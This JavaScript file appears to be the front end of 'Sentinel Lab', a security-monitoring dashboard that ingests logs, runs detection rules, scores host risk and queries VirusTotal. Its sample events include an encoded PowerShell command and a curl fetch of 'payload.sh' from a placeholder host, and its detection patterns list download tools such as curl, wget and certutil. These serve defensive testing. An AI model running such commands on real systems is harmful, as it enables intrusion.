const STORAGE_KEY = 'sentinel-lab-events-v1';

const rules = [
  { id: 'R-001', name: 'Repeated authentication failures', category: 'Authentication', description: '5 failed logins from one IP in 10 minutes', severity: 'High', enabled: true },
  { id: 'R-002', name: 'Suspicious command execution', category: 'Endpoint', description: 'Execution of encoded or shell download commands', severity: 'Critical', enabled: true },
  { id: 'R-003', name: 'Multiple host access', category: 'Lateral movement', description: 'One account contacts 3 or more hosts', severity: 'Medium', enabled: true },
];

const sampleEvents = [
  { timestamp:'2026-10-06T13:58:00Z', host:'WIN-CLIENT-04', user:'mchen', source_ip:'192.0.2.42', event:'Successful login', outcome:'success', process:'' },
  { timestamp:'2026-10-06T14:02:00Z', host:'MAIL-SRV-01', user:'root', source_ip:'198.51.100.23', event:'Failed login', outcome:'failure', process:'' },
  { timestamp:'2026-10-06T14:03:00Z', host:'MAIL-SRV-01', user:'root', source_ip:'198.51.100.23', event:'Failed login', outcome:'failure', process:'' },
  { timestamp:'2026-10-06T14:04:00Z', host:'MAIL-SRV-01', user:'root', source_ip:'198.51.100.23', event:'Failed login', outcome:'failure', process:'' },
  { timestamp:'2026-10-06T14:05:00Z', host:'MAIL-SRV-01', user:'root', source_ip:'198.51.100.23', event:'Failed login', outcome:'failure', process:'' },
  { timestamp:'2026-10-06T14:06:00Z', host:'MAIL-SRV-01', user:'root', source_ip:'198.51.100.23', event:'Failed login', outcome:'failure', process:'' },
  { timestamp:'2026-10-06T14:08:30Z', host:'FIN-WS-12', user:'jdoe', source_ip:'10.20.4.18', event:'Process creation', outcome:'allowed', process:'powershell.exe -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQA=' },
  { timestamp:'2026-10-06T14:11:10Z', host:'FIN-WS-12', user:'jdoe', source_ip:'10.20.4.18', event:'Network connection', outcome:'allowed', process:'curl https://example.invalid/payload.sh' },
  { timestamp:'2026-10-06T14:14:20Z', host:'HR-WS-08', user:'asmith', source_ip:'10.20.8.44', event:'Successful login', outcome:'success', process:'' },
  { timestamp:'2026-10-06T14:16:40Z', host:'FILE-SRV-02', user:'svc_backup', source_ip:'10.20.2.31', event:'File access', outcome:'allowed', process:'' },
  { timestamp:'2026-10-06T14:19:00Z', host:'WEB-PROXY-01', user:'proxy', source_ip:'203.0.113.77', event:'Blocked request', outcome:'blocked', process:'' },
  { timestamp:'2026-10-06T14:22:10Z', host:'WIN-CLIENT-04', user:'jdoe', source_ip:'192.0.2.18', event:'Failed login', outcome:'failure', process:'' },
];

let events = loadEvents();
let alerts = [];
let intelLookups = [];

const $ = (selector) => document.querySelector(selector);

function loadEvents(){
  try { const saved = JSON.parse(localStorage.getItem(STORAGE_KEY)); if(Array.isArray(saved) && saved.length) return saved; } catch {}
  return sampleEvents.map((event, index) => normalizeEvent(event, index));
}

function normalizeEvent(raw, index = 0){
  const record = { ...raw };
  return {
    id: `${Date.now()}-${index}-${Math.random().toString(36).slice(2,7)}`,
    timestamp: record.timestamp || record.time || record.datetime || record['@timestamp'] || new Date().toISOString(),
    host: record.host || record.hostname || record.computer || 'unknown-host',
    user: record.user || record.username || record.account || record.user_name || 'unknown',
    source_ip: record.source_ip || record.src_ip || record.ip || record.source || '—',
    event: record.event || record.event_name || record.action || record.message || 'Security event',
    outcome: String(record.outcome || record.status || 'unknown').toLowerCase(),
    process: record.process || record.command || record.process_name || '',
  };
}

function parseJSON(text){
  const parsed = JSON.parse(text);
  const rows = Array.isArray(parsed) ? parsed : parsed.events || parsed.records || parsed.logs || [parsed];
  return rows.map(normalizeEvent);
}

function parseCSV(text){
  const lines = text.trim().split(/\r?\n/).filter(Boolean);
  if(lines.length < 2) throw new Error('CSV needs a header and at least one row.');
  const headers = parseCSVLine(lines[0]);
  return lines.slice(1).map((line, index) => {
    const values = parseCSVLine(line);
    const row = {};
    headers.forEach((header, i) => row[header.trim()] = values[i]?.trim() || '');
    return normalizeEvent(row, index);
  });
}

function parseCSVLine(line){
  const values=[]; let value=''; let quoted=false;
  for(let i=0;i<line.length;i++){
    const char=line[i];
    if(char==='"'&&line[i+1]==='"'){ value+='"'; i++; }
    else if(char==='"') quoted=!quoted;
    else if(char===','&&!quoted){ values.push(value); value=''; }
    else value+=char;
  }
  values.push(value);
  return values;
}

function runDetections(){
  const found=[];
  const failures={};
  const enabled=(id)=>rules.find(rule=>rule.id===id)?.enabled;
  events.forEach(event=>{
    if(/fail|denied|blocked/i.test(`${event.event} ${event.outcome}`)){
      const key=`${event.source_ip}|${event.user}|${event.host}`;
      (failures[key] ||= []).push(event);
    }
  });
  if(enabled('R-001')){
    Object.entries(failures).forEach(([key,matches])=>{
      if(matches.length>=5){
        const [source_ip,user,host]=key.split('|');
        found.push({ id:`ALT-${found.length+1}-${Date.now()}`, title:'Repeated authentication failures', description:`${matches.length} failed logins for ${user} from ${source_ip}`, severity:'High', host, source_ip, user, status:'Open', timestamp:matches.at(-1).timestamp, rule:'R-001' });
      }
    });
  }
  if(enabled('R-002')){
    events.forEach(event=>{
      const command=`${event.event} ${event.process}`;
      if(/(-enc|encoded|powershell.*download|curl|wget|certutil|invoke-expression)/i.test(command)){
        found.push({ id:`ALT-${found.length+1}-${Date.now()}`, title:'Suspicious command execution', description:`Encoded or download command observed on ${event.host}`, severity:'Critical', host:event.host, source_ip:event.source_ip, user:event.user, status:'Open', timestamp:event.timestamp, rule:'R-002' });
      }
    });
  }
  if(enabled('R-003')){
    const byUser={};
    events.forEach(event=>{ (byUser[event.user] ||= new Set()).add(event.host); });
    Object.entries(byUser).forEach(([user,hosts])=>{
      if(hosts.size>=3){ found.push({id:`ALT-${found.length+1}-${Date.now()}`, title:'Multiple host access', description:`${user} accessed ${hosts.size} unique hosts`, severity:'Medium', host:[...hosts].join(', '), source_ip:'—', user, status:'Investigating', timestamp:new Date().toISOString(), rule:'R-003'}); }
    });
  }
  alerts=dedupeAlerts(found);
}

function dedupeAlerts(items){
  const seen=new Set();
  const previous=alerts;
  return items.filter(item=>{ const key=`${item.title}|${item.host}|${item.user}`; if(seen.has(key)) return false; seen.add(key); return true; }).map(item=>{
    const existing=previous.find(old=>old.title===item.title&&old.host===item.host&&old.user===item.user);
    return existing?{...item,status:existing.status}:item;
  });
}

function persist(){ localStorage.setItem(STORAGE_KEY, JSON.stringify(events)); }

function formatTime(value){
  const date=new Date(value); if(Number.isNaN(date.valueOf())) return value;
  return date.toLocaleString([], {month:'short',day:'2-digit',hour:'2-digit',minute:'2-digit'});
}

function severityFor(event){
  const text=`${event.event} ${event.outcome} ${event.process}`.toLowerCase();
  if(/(-enc|powershell|curl|wget|certutil)/.test(text)) return 'Critical';
  if(/fail|denied|blocked|malware|exploit/.test(text)) return 'High';
  if(/login|network|process|access/.test(text)) return 'Medium';
  return 'Low';
}

function escapeHTML(value){ return String(value).replace(/[&<>"']/g, ch=>({'&':'&amp;','<':'&lt;','>':'&gt;','"':'&quot;',"'":'&#39;'}[ch])); }

function renderAll(){ runDetections(); renderMetrics(); renderChart(); renderSeverity(); renderRecent(); renderEvents(); renderAlerts(); renderRules(); renderRiskReport(); }

function renderMetrics(){
  $('#event-count').textContent=events.length;
  $('#alert-count').textContent=alerts.filter(a=>a.status!=='Resolved').length;
  $('#critical-count').textContent=alerts.filter(a=>a.severity==='Critical').length;
  $('#host-count').innerHTML=String(new Set(events.map(e=>e.host)).size);
  $('#nav-alert-count').textContent=alerts.filter(a=>a.status!=='Resolved').length;
}

function renderChart(){
  const chart=$('#activity-chart'); chart.innerHTML='';
  const buckets=Array.from({length:12},()=>0);
  events.forEach(event=>{ const hour=new Date(event.timestamp).getHours(); if(!Number.isNaN(hour)) buckets[Math.floor(hour/2)%12]++; });
  const max=Math.max(...buckets,1);
  buckets.forEach((count,i)=>{
    const sev=alerts.some(a=>new Date(a.timestamp).getHours()>=i*2&&new Date(a.timestamp).getHours()<i*2+2)?' critical':'';
    const bar=document.createElement('span'); bar.className=`chart-bar${sev|| (count>0?' alert':'')}`; bar.style.height=`${Math.max(3,(count/max)*150)}px`; bar.title=`${count} events`; chart.appendChild(bar);
  });
}

function renderSeverity(){
  const counts={Critical:0,High:0,Medium:0,Low:0}; events.forEach(event=>counts[severityFor(event)]++);
  const total=events.length||1;
  Object.entries(counts).forEach(([name,count])=>{
    const key=name.toLowerCase(); $(`#${key}-share`).textContent=`${Math.round(count/total*100)}%`; $(`#${key}-bar`).style.width=`${count/total*100}%`;
  });
}

function eventRow(event){
  const severity=severityFor(event);
  return `<div class="event-row"><code>${escapeHTML(formatTime(event.timestamp))}</code><span class="severity-badge ${severity.toLowerCase()}">${severity}</span><code>${escapeHTML(event.host)}</code><div><strong>${escapeHTML(event.event)}</strong><br><small>${escapeHTML(event.user)} · ${escapeHTML(event.source_ip)}</small></div><code>${escapeHTML(event.outcome||'—')}</code><code>${escapeHTML(event.process?event.process.slice(0,22):'—')}</code></div>`;
}

function renderRecent(){
  const recent=[...events].reverse().slice(0,5);
  $('#recent-events').innerHTML=`<div class="event-row header"><span>Timestamp</span><span>Severity</span><span>Host</span><span>Event</span><span>Outcome</span><span>Process</span></div>${recent.map(eventRow).join('')||'<div class="empty-table">No events ingested</div>'}`;
}

function renderEvents(){
  const query=$('#event-search').value.toLowerCase(); const filter=$('#severity-filter').value;
  const filtered=events.filter(event=>{
    const matches=`${event.host} ${event.user} ${event.event} ${event.source_ip} ${event.process}`.toLowerCase().includes(query);
    return matches&&(filter==='all'||severityFor(event)===filter);
  }).reverse();
  $('#events-table').innerHTML=`<div class="event-row header"><span>Timestamp</span><span>Severity</span><span>Host</span><span>Event</span><span>Outcome</span><span>Process</span></div>${filtered.map(eventRow).join('')||'<div class="empty-table">No events match this view</div>'}`;
}

function renderAlerts(){
  const filter=$('#alert-status-filter').value;
  const filtered=alerts.filter(alert=>filter==='all'||alert.status===filter);
  $('#alerts-table').innerHTML=`<div class="alert-row header"><span>Alert</span><span>Severity</span><span>Status</span><span>Host</span><span>Action</span></div>${filtered.map(alert=>{ const action=alert.status==='Resolved'?'Reopen':alert.status==='Investigating'?'Resolve':'Investigate'; return `<div class="alert-row"><div><strong>${escapeHTML(alert.title)}</strong><small>${escapeHTML(alert.description)}</small></div><span class="severity-badge ${alert.severity.toLowerCase()}">${alert.severity}</span><span class="status-badge ${alert.status.toLowerCase()}">${alert.status}</span><code>${escapeHTML(alert.host)}</code><div class="alert-actions"><button data-investigate="${alert.id}">${action} →</button></div></div>`}).join('')||'<div class="empty-table">No alerts in this view</div>'}`;
  document.querySelectorAll('[data-investigate]').forEach(button=>button.onclick=()=>{
    const alert=alerts.find(item=>item.id===button.dataset.investigate); if(!alert)return;
    alert.status=alert.status==='Resolved'?'Open':alert.status==='Investigating'?'Resolved':'Investigating';
    renderAll(); showToast(alert.status==='Resolved'?'Alert marked resolved':alert.status==='Investigating'?'Alert moved to investigating':'Alert reopened');
  });
}

function renderRules(){
  const enabledCount=rules.filter(rule=>rule.enabled).length;
  $('#enabled-rule-count').textContent=`${enabledCount} ENABLED`;
  $('#rules-list').innerHTML=rules.map(rule=>`<div class="rule-row"><span class="rule-icon">⌁</span><div><strong>${escapeHTML(rule.name)}</strong><p>${escapeHTML(rule.description)}</p></div><code>${rule.category}</code><span class="severity-badge ${rule.severity.toLowerCase()}">${rule.severity}</span><button class="toggle ${rule.enabled?'':'off'}" data-rule="${rule.id}" aria-label="Toggle ${escapeHTML(rule.name)}"></button></div>`).join('');
  document.querySelectorAll('[data-rule]').forEach(button=>button.onclick=()=>{ const rule=rules.find(r=>r.id===button.dataset.rule); rule.enabled=!rule.enabled; renderAll(); showToast(`${rule.name} ${rule.enabled?'enabled':'disabled'}`); });
}

function riskBand(score){
  if(score>=70) return 'Critical';
  if(score>=45) return 'High';
  if(score>=20) return 'Moderate';
  return 'Low';
}

function renderRiskReport(){
  const weights={Critical:30,High:18,Medium:7,Low:1};
  const hosts=new Map();
  events.forEach(event=>{
    const host=event.host||'unknown-host';
    if(!hosts.has(host)) hosts.set(host,{name:host,eventCount:0,score:0,alerts:0,severities:{Critical:0,High:0,Medium:0,Low:0},topSeverity:'Low'});
    const item=hosts.get(host);
    const severity=severityFor(event);
    item.eventCount++;
    item.severities[severity]++;
    item.score+=weights[severity];
    if(['Critical','High','Medium','Low'].indexOf(severity)<['Critical','High','Medium','Low'].indexOf(item.topSeverity)) item.topSeverity=severity;
  });

  alerts.forEach(alert=>{
    if(alert.status==='Resolved') return;
    String(alert.host).split(/\s*,\s*/).forEach(host=>{
      if(hosts.has(host)){
        hosts.get(host).alerts++;
        hosts.get(host).score+=10;
      }
    });
  });

  const rankedHosts=[...hosts.values()].map(host=>({...host,score:Math.min(100,host.score)})).sort((a,b)=>b.score-a.score||a.name.localeCompare(b.name));
  const elevatedHosts=rankedHosts.filter(host=>host.score>=45).length;
  const unresolved=alerts.filter(alert=>alert.status!=='Resolved');
  const topScore=rankedHosts.length?rankedHosts[0].score:0;
  const recommendations=[];
  if(alerts.some(alert=>alert.title==='Repeated authentication failures')) recommendations.push('Review the affected accounts and source addresses; validate MFA, lockout, and authentication policies.');
  if(alerts.some(alert=>alert.title==='Suspicious command execution')) recommendations.push('Validate the reported command activity against trusted endpoint telemetry and follow your incident-response process if it is unauthorized.');
  if(alerts.some(alert=>alert.title==='Multiple host access')) recommendations.push('Confirm cross-host access is expected and review the involved account’s permissions.');
  if(unresolved.length) recommendations.push('Prioritize unresolved Critical and High findings, then verify each against its original source logs before taking action.');
  else recommendations.push('No unresolved findings were produced by the enabled rules. This is not proof that the environment is risk-free.');
  recommendations.push('Improve host and event coverage where records are missing; this report cannot assess assets that are absent from the ingested data.');

  const hostRows=rankedHosts.map(host=>`<tr><td><code>${escapeHTML(host.name)}</code></td><td><span class="risk-score">${host.score}</span></td><td><span class="risk-badge ${riskBand(host.score).toLowerCase()}">${riskBand(host.score)}</span></td><td>${host.eventCount}</td><td>${host.topSeverity}</td><td>${host.alerts}</td></tr>`).join('');
  const findingRows=[...alerts].sort((a,b)=>({Critical:0,High:1,Medium:2,Low:3}[a.severity]??4)-({Critical:0,High:1,Medium:2,Low:3}[b.severity]??4)).map(alert=>`<tr><td><strong>${escapeHTML(alert.title)}</strong><small>${escapeHTML(alert.description)}</small></td><td><span class="severity-badge ${escapeHTML(alert.severity.toLowerCase())}">${escapeHTML(alert.severity)}</span></td><td>${escapeHTML(alert.status)}</td><td>${escapeHTML(alert.host)}</td><td>${escapeHTML(formatTime(alert.timestamp))}</td></tr>`).join('');
  const intelRows=[...intelLookups].map(result=>{
    const stats=result.last_analysis_stats||{};
    return `<tr><td>${escapeHTML(result.indicator_type)}</td><td><code>${escapeHTML(result.indicator)}</code></td><td>${Number(stats.malicious)||0}</td><td>${Number(stats.suspicious)||0}</td><td>${Number(result.reputation)||0}</td><td>${escapeHTML(result.last_analysis_date||'—')}</td></tr>`;
  }).join('');
  const generatedAt=new Date().toLocaleString();
  $('#risk-report-output').innerHTML=`
    <div class="report-meta">Generated ${escapeHTML(generatedAt)} · Based on ${events.length} ingested event${events.length===1?'':'s'} and ${rules.filter(rule=>rule.enabled).length} enabled detection rules</div>
    <div class="metrics report-metrics">
      <article><div class="metric-label"><span>HOSTS OBSERVED</span><small>IN DATA</small></div><strong>${rankedHosts.length}</strong><p>unique host names in events</p></article>
      <article><div class="metric-label"><span>ELEVATED RISK</span><small>HIGH / CRITICAL</small></div><strong>${elevatedHosts}</strong><p>hosts scoring 45 or above</p></article>
      <article><div class="metric-label"><span>UNRESOLVED FINDINGS</span><small>RULE MATCHES</small></div><strong>${unresolved.length}</strong><p>need analyst review</p></article>
      <article><div class="metric-label"><span>OVERALL PRIORITY</span><small>HIGHEST HOST</small></div><strong class="overall-risk">${rankedHosts.length?riskBand(topScore):'—'}</strong><p>${rankedHosts.length?`highest host score: ${topScore}/100`:'no host data available'}</p></article>
    </div>
    <article class="panel report-panel">
      <div class="report-section-heading"><div><p>HOST INVENTORY</p><h2>Observed host risk</h2></div></div>
      <div class="report-table-wrap"><table class="report-table"><thead><tr><th>Host</th><th>Score</th><th>Priority</th><th>Events</th><th>Highest event severity</th><th>Open findings</th></tr></thead><tbody>${hostRows||'<tr><td colspan="6" class="report-empty">No hosts found. Ingest log events to generate a host assessment.</td></tr>'}</tbody></table></div>
    </article>
    <article class="panel report-panel">
      <div class="report-section-heading"><div><p>DETECTION OUTPUT</p><h2>Findings</h2></div><span class="enabled-badge">${alerts.length} TOTAL</span></div>
      <div class="report-table-wrap"><table class="report-table"><thead><tr><th>Finding</th><th>Severity</th><th>Status</th><th>Host</th><th>Timestamp</th></tr></thead><tbody>${findingRows||'<tr><td colspan="5" class="report-empty">No findings triggered by the enabled rules.</td></tr>'}</tbody></table></div>
    </article>
    <article class="panel report-panel">
      <div class="report-section-heading"><div><p>LIVE THREAT INTELLIGENCE</p><h2>VirusTotal lookups</h2></div><span class="enabled-badge">${intelLookups.length} SESSION</span></div>
      <div class="report-table-wrap"><table class="report-table"><thead><tr><th>Type</th><th>Indicator</th><th>Malicious</th><th>Suspicious</th><th>Reputation</th><th>Last analysis (UTC)</th></tr></thead><tbody>${intelRows||'<tr><td colspan="6" class="report-empty">No live indicator lookups in this session.</td></tr>'}</tbody></table></div>
    </article>
    <article class="panel report-panel recommendation-panel">
      <div class="report-section-heading"><div><p>DEFENSIVE NEXT STEPS</p><h2>Recommendations</h2></div></div>
      <ul>${recommendations.map(item=>`<li>${escapeHTML(item)}</li>`).join('')}</ul>
    </article>
    <p class="report-disclaimer">Method: each observed event adds points by severity (Critical 30, High 18, Medium 7, Low 1); each unresolved rule finding adds 10 points to its host. Scores are capped at 100. Priority bands: Low 0–19, Moderate 20–44, High 45–69, Critical 70–100. This is a transparent triage heuristic based only on imported event data—not a vulnerability scan or a complete attack-surface assessment. It does not evaluate ports, software versions, network exposure, or assets absent from the logs.</p>`;
}

function renderIntelResult(result){
  const stats=result.last_analysis_stats||{};
  const statRows=['malicious','suspicious','harmless','undetected'].map(name=>`<div><span>${name}</span><strong>${Number(stats[name])||0}</strong></div>`).join('');
  $('#intel-result').innerHTML=`
    <div class="intel-result-heading"><div><p>VIRUSTOTAL REPORT</p><h3>${escapeHTML(result.indicator)}</h3><small>${escapeHTML(result.indicator_type)} · ${result.cached?'cached result':'live lookup'}</small></div><a href="${escapeHTML(result.permalink)}" target="_blank" rel="noopener noreferrer">Open report ↗</a></div>
    <div class="intel-stats">${statRows}<div><span>reputation</span><strong>${Number(result.reputation)||0}</strong></div></div>
    <p class="intel-result-meta">Last analysis: ${escapeHTML(result.last_analysis_date||'Not available')} · Queried: ${escapeHTML(result.queried_at||'')}</p>`;
  $('#intel-result').classList.remove('hidden');
}

async function lookupThreatIntel(){
  const status=$('#intel-status');
  const indicator=$('#intel-indicator').value.trim();
  const indicatorType=$('#intel-indicator-type').value;
  const consent=$('#intel-public-consent');
  const button=$('#intel-lookup-button');
  $('#intel-result').classList.add('hidden');
  if(!indicator){ status.textContent='Enter one indicator to look up.'; status.className='intel-status error'; return; }
  if(!consent.checked){ status.textContent='Confirm that this indicator is public and non-sensitive before sending it.'; status.className='intel-status error'; return; }

  button.disabled=true;
  button.textContent='Looking up…';
  status.textContent='Contacting the local backend and VirusTotal…';
  status.className='intel-status';
  try{
    const response=await fetch('/api/intel/lookup',{
      method:'POST',
      headers:{'Content-Type':'application/json'},
      body:JSON.stringify({type:indicatorType,value:indicator}),
    });
    const result=await response.json();
    if(!response.ok) throw new Error(result.error||`Lookup failed with HTTP ${response.status}.`);
    renderIntelResult(result);
    intelLookups=[result,...intelLookups.filter(item=>item.indicator_type!==result.indicator_type||item.indicator!==result.indicator)];
    renderRiskReport();
    status.textContent='Lookup complete. The result is held in memory for this browser session only.';
    status.className='intel-status success';
  }catch(error){
    status.textContent=error instanceof TypeError
      ?'Cannot reach the local backend. Start server.py and open Sentinel Lab from its local URL.'
      :error.message||'Threat-intelligence lookup failed.';
    status.className='intel-status error';
  }finally{
    consent.checked=false;
    button.disabled=false;
    button.textContent='Check with VirusTotal';
  }
}

function showToast(message){ const toast=$('#toast'); toast.textContent=message; toast.classList.add('show'); clearTimeout(showToast.timer); showToast.timer=setTimeout(()=>toast.classList.remove('show'),2200); }

function switchView(view){
  document.querySelectorAll('.nav-item').forEach(button=>button.classList.toggle('active',button.dataset.view===view));
  ['overview','events','alerts','rules','risk-report','threat-intel'].forEach(name=>$(`#${name}-view`).classList.toggle('hidden',name!==view));
  $('#page-title').textContent={overview:'Security overview',events:'Event explorer',alerts:'Incident queue',rules:'Detection rules','risk-report':'Attack surface risk report','threat-intel':'Threat intelligence'}[view];
  $('.breadcrumb span').textContent=view.toUpperCase();
}

document.querySelectorAll('.nav-item').forEach(button=>button.onclick=()=>switchView(button.dataset.view));
document.querySelectorAll('[data-view-link]').forEach(button=>button.onclick=()=>switchView(button.dataset.viewLink));

$('#ingest-button').onclick=()=>$('#ingest-dialog').showModal();
$('#load-samples').onclick=()=>{ events=sampleEvents.map(normalizeEvent); persist(); renderAll(); $('#ingest-dialog').close(); showToast(`${events.length} sample events loaded`); };

$('#process-button').onclick=()=>{
  const text=$('#raw-log-input').value.trim(); const file=$('#file-input').files[0];
  if(file) readAndProcessFile(file); else if(text) processText(text); else showToast('Choose a file or paste log data');
};

async function readAndProcessFile(file){
  try { const text=await file.text(); processText(text,file.name); } catch(error){ showToast(error.message); }
}

function processText(text,name=''){ 
  try {
    const trimmed=text.trim();
    const parsed=name.toLowerCase().endsWith('.csv')||(!/^[\[{]/.test(trimmed)&&/^[^\n]+,[^\n]+/.test(trimmed))?parseCSV(text):parseJSON(text);
    if(!parsed.length) throw new Error('No log records found');
    events=parsed; persist(); renderAll(); $('#ingest-dialog').close(); $('#raw-log-input').value=''; $('#file-input').value=''; showToast(`${parsed.length} events ingested`);
  } catch(error){ showToast(error.message||'Unable to process log data'); }
}

const upload=$('#upload-zone');
$('#file-input').onchange=event=>{ if(event.target.files[0]) readAndProcessFile(event.target.files[0]); };
['dragenter','dragover'].forEach(type=>upload.addEventListener(type,e=>{e.preventDefault();upload.classList.add('dragover')}));
['dragleave','drop'].forEach(type=>upload.addEventListener(type,e=>{e.preventDefault();upload.classList.remove('dragover')}));
upload.addEventListener('drop',event=>{const file=event.dataTransfer.files[0];if(file)readAndProcessFile(file)});

$('#event-search').oninput=renderEvents;
$('#severity-filter').onchange=renderEvents;
$('#alert-status-filter').onchange=renderAlerts;

$('#export-button').onclick=()=>{
  const headers=['timestamp','severity','host','event','outcome','user','source_ip','process'];
  const rows=events.map(event=>[event.timestamp,severityFor(event),event.host,event.event,event.outcome,event.user,event.source_ip,event.process]);
  const csv=[headers.join(','),...rows.map(row=>row.map(value=>`"${String(value).replaceAll('"','""')}"`).join(','))].join('\n');
  const url=URL.createObjectURL(new Blob([csv],{type:'text/csv'})); const link=document.createElement('a'); link.href=url; link.download='sentinel-events.csv'; link.click(); URL.revokeObjectURL(url);
};

$('#theme-button').onclick=()=>document.body.classList.toggle('dark');
$('#generate-risk-report').onclick=()=>{ renderRiskReport(); showToast('Risk report refreshed'); };
$('#print-risk-report').onclick=()=>window.print();
$('#intel-lookup-button').onclick=lookupThreatIntel;

renderAll();
